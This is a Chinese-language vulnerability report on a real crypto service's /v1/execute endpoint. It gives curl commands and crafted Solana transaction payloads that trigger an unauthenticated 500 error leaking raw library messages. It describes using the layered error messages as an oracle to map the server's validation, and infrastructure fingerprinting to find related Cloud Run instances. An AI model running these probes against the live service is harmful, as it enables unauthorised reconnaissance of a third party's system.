# DZap zap.<主域> POST /v1/execute：零鉴权 500 直出 @solana/web3.js 原生异常

## 1. 前置条件

- 目标公网可达。实测链路：Cloudflare 边缘 → GCP Cloud Run 源站。
- **零账号 / 零 Cookie / 零 Authorization / 零 API Key**，不需要任何业务令牌。
- 必须直连：`curl --noproxy '*'`（或 urllib `ProxyHandler({})`）。走本机 mitm 代理时边缘会改写响应、且平台采不到流量，是本类目标最常见的假阴性来源。
- 串行发，别打满 60/60s 的限流桶。

## 2. 用「错误文案」把服务端校验层序标出来

这是本条条目的核心复用价值：同一个接口，不同 payload 会把服务端卡在不同阶段，文案逐层不同。

| 阶段 | 请求体 | 回执 |
|---|---|---|
| ① 字段级 schema | `{}` | `400 {"status":"error","message":"chainId must be a number"}` |
| ② 数组元素取值 | `{"chainId":7565164,"txnData":{"transactions":[{}]}}` | `400 ...txnData.transactions[0].data must be a base64 string` |
| ③ **交易反序列化（本漏洞）** | 签名数组长度 ≠ `header.numRequiredSignatures` 的 v0 交易 base64 | `500 {"status":"error","message":"Expected signatures length to be equal to the number of required signatures"}` |
| ④ track 指令存在性 | 自建合法、但**不含** DZap track 指令的交易 | `400 {"status":"error","message":"Track instruction not found"}` |
| ⑤ Solana RPC simulate | 原样 `/v1/buildTx` 返回的交易 | `400 {"status":"error","message":"SVM RPC error -32002: Transaction simulation failed"}` |

③ 的响应头（同一次请求）：

```
HTTP/2 500
content-type: application/json; charset=utf-8
x-ratelimit-limit: 60
x-ratelimit-window: 60
server: cloudflare
x-cloud-trace-context: <redacted>;o=1
```

## 3. 复现命令

```bash
H='https://zap.dzap.io'

# 0) 基线：必须是 400 chainId must be a number，否则没打到业务代码
curl -sS --noproxy '*' -X POST "$H/v1/execute" \
  -H 'Content-Type: application/json' --data '{}'

# 1) 第二层
curl -sS --noproxy '*' -X POST "$H/v1/execute" \
  -H 'Content-Type: application/json' \
  --data '{"chainId":7565164,"txnData":{"transactions":[{}]}}'

# 2) 主判据
curl -sS --noproxy '*' -D hdr.txt -X POST "$H/v1/execute" \
  -H 'Content-Type: application/json' \
  --data '{"chainId":7565164,"txnData":{"transactions":[{"data":"<BASE64_V0_TX_BAD_SIG_COUNT>"}]},"txnId":"0x<64位hex任意值>"}'

# 3) 两条对照
#    Track instruction not found
#    SVM RPC error -32002: Transaction simulation failed
```

交易构造：自建 Ed25519 密钥对（本例用 nacl）→ 组 v0（VersionedTransaction）message → 序列化时让 `signatures` 数组长度与 `message.header.numRequiredSignatures` 差 1 → base64。
发送前务必用自写的 base58/versioned-tx 解析器做 `serialize → parse → serialize` round-trip，逐字节一致再发；字节不对时库会先报别的反序列化错误，③ 的判据就不成立。

## 4. 判据

成立：

- HTTP 状态码 **500**，`content-type: application/json`；
- `message` 恰为 `Expected signatures length to be equal to the number of required signatures`（原样、无外层包装、无堆栈、无路径）；
- 同一 host 上 ①②④⑤ 四条能各自复现出**不同**的状态码 + 文案。

不成立 / 需重判：

- 所有异常都回同一个 500 文案 → 目标已加统一 try/catch 或前置 WAF，本条 oracle 失效；
- 回的是 HTML 错误页 / 502 / 000 → 走了代理或打到边缘默认桩。

## 5. 价值与边界

- **可作校验层 oracle**：把任意构造的 payload 发进去，靠 400/500 文案的差异精确知道服务端解析到哪一步、缺哪个字段、哪层拒绝，极大加速后续契约反推。
- **附带指纹**：`x-ratelimit-limit: 60 / x-ratelimit-window: 60` 揭示频率策略；`server: cloudflare` + `x-cloud-trace-context` 揭示 Cloudflare → GCP Cloud Run 架构，便于横向找同项目其它 `*.run.app` 实例。
- **危害有限**：仅泄露框架/库的原生错误文案与少量架构信息，不直接带出数据或资金操作能力，定 low。
- 测限流时严格按 60/60s 桶来控制节奏，别把信息暴露验证做成压测。

## 6. 常见失败原因

1. 没加 `--noproxy '*'`：回 502/000 或响应体被改写。
2. `chainId` 不是 7565164：走到别的链分支，报错内容完全不同。
3. 交易 base64 本身不合法（不是合法 message 结构）：报的是另一条反序列化错误。
4. 目标版本升级后把库异常包进了统一错误结构：`message` 变成 `Internal Server Error` 之类，判据即失效，需重新标定层序。